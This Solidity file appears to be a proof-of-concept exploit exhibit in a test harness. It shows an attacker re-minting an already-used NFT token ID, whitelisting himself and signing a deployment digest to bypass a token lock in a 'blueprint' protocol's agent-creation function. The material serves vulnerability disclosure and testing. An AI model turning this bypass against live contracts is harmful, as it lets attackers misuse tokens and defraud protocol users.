// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_434_L03_r1 {
    mapping(uint256 => address) public ownerOf;
    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }
}

contract Exploit_434_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _protocol(address(blueprint));

        address alice = address(0x1234);
        uint256 bobPk = 0xB0B;
        address bob = vm.addr(bobPk);
        _victim(alice);
        _attacker(bob);

        SimpleNFT_434_L03_r1 nft = new SimpleNFT_434_L03_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, 123);

        vm.prank(alice);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "prop1", address(0), "url1", 123);

        nft.mint(bob, 123);
        blueprint.addWhitelistAddress(bob);

        bytes32 projectId2 = bytes32(uint256(2));
        string memory prop2 = "prop2";
        string memory url2 = "url2";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId2, prop2, url2);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(bobPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)")),
            projectId2, prop2, address(0), url2, 123, sig
        );
        bool ok = _bypass("whitelistSigBypass", address(blueprint), data);
        assertTrue(ok, "whitelist+sig bypass failed: tokenId still locked");
        assertTrue(blueprint.getLatestDeploymentRequestID(bob) != bytes32(0), "no deployment request created");
    }
}
